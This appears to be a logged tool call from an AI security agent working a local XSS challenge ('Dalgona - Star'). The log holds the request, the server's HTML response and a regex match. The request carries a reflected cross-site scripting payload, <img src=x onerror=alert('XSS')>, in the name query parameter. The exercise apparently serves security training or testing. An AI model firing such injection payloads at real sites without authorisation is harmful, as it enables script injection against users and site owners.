# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3Mr0ut7mF3xVdzXKAWuD2XZHKro
- **Identifier**: xss_img_payload

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 5
delay-seconds: 0
form: {}
fuzztag: false
https: auto
max-body-size: 4096
max-requests: 100
method: GET
query:
    name: <img src=x onerror=alert('XSS')>
redirect-times: 3
regexp-match: solution-text|Fail|flag|XSS
runtime_id: c781966e-c8de-4aa5-9ba3-bd37c0311fd7
timeout: 10
url: http://127.0.0.1:32848/page
variables: {}
``````````

## Execution Result Preview

``````````
RESULT:
{
  "artifact_error": null,
  "body_size": 918,
  "duration_ms": 2180,
  "filter_reason": "",
  "filtered": false,
  "keyword": "",
  "keyword_match_count": 0,
  "redirect_count": 0,
  "regexp": "solution-text|Fail|flag|XSS",
  "regexp_match_count": 1,
  "regexp_valid": true,
  "request_built": true,
  "request_completed": true,
  "request_sent": true,
  "response_received": true,
  "status_code": 200,
  "transport_error": null
}

OBSERVATIONS:
[info] request: GET http://127.0.0.1:32848/page
[info] request packet (228 bytes):
GET /page?name=%3Cimg+src%3Dx+onerror%3Dalert%28%27XSS%27%29%3E HTTP/1.1
Host: 127.0.0.1:32848
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] response: HTTP/1.0 200 OK (body size: 918)
[info] response packet (1073 bytes):
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Tue, 01 Dec 2026 02:53:26 GMT
Content-Length: 918


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss22.css">
            <title>Dalgona - Star</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/new_star.png" alt="Start" width="150" height="150"><br>Let the game begin. Good Luck</div>
                    <input type=text name=name placeholder="Enter your name...">
                    
                </form>
            </div>
        </div>
    </html>

[info] [form-endpoint hint] This response contains an HTML <form> / form-submit JS. The likely login/form fields are: [name]. Such form endpoints usually expect application/x-www-form-urlencoded (use post-params), NOT a JSON body — even when the API response is JSON. Verify the real encoding (e.g. via the page's JS) before sending.
[info] searching regexp pattern: solution-text|Fail|flag|XSS
[info] regexp match:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/new_star.png" alt="Start" width="150" height="150"><br>Let the game begin. Good Luck</div>
                                        ^~~~~~~~~~~~~~                                                                                                                       
  23 |                     <input type=text name=name placeholder="Enter your name...">
  24 |                     
  25 |                 </form>



ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/51_session_20261201_c7819/task_react-http12700132848the_main_goal_i-3Mr0pqdI/tool_calls/4_do_http_request_xss_img_payload/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/51_session_20261201_c7819/task_react-http12700132848the_main_goal_i-3Mr0pqdI/tool_calls/4_do_http_request_xss_img_payload/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/51_session_20261201_c7819/task_react-http12700132848the_main_goal_i-3Mr0pqdI/tool_calls/4_do_http_request_xss_img_payload/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/51_session_20261201_c7819/task_react-http12700132848the_main_goal_i-3Mr0pqdI/tool_calls/4_do_http_request_xss_img_payload/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/51_session_20261201_c7819/task_react-http12700132848the_main_goal_i-3Mr0pqdI/tool_calls/4_do_http_request_xss_img_payload/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/51_session_20261201_c7819/task_react-http12700132848the_main_goal_i-3Mr0pqdI/tool_calls/4_do_http_request_xss_img_payload/result.json)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/51_session_20261201_c7819/task_react-http12700132848the_main_goal_i-3Mr0pqdI/tool_calls/4_do_http_request_xss_img_payload/manifest.json)
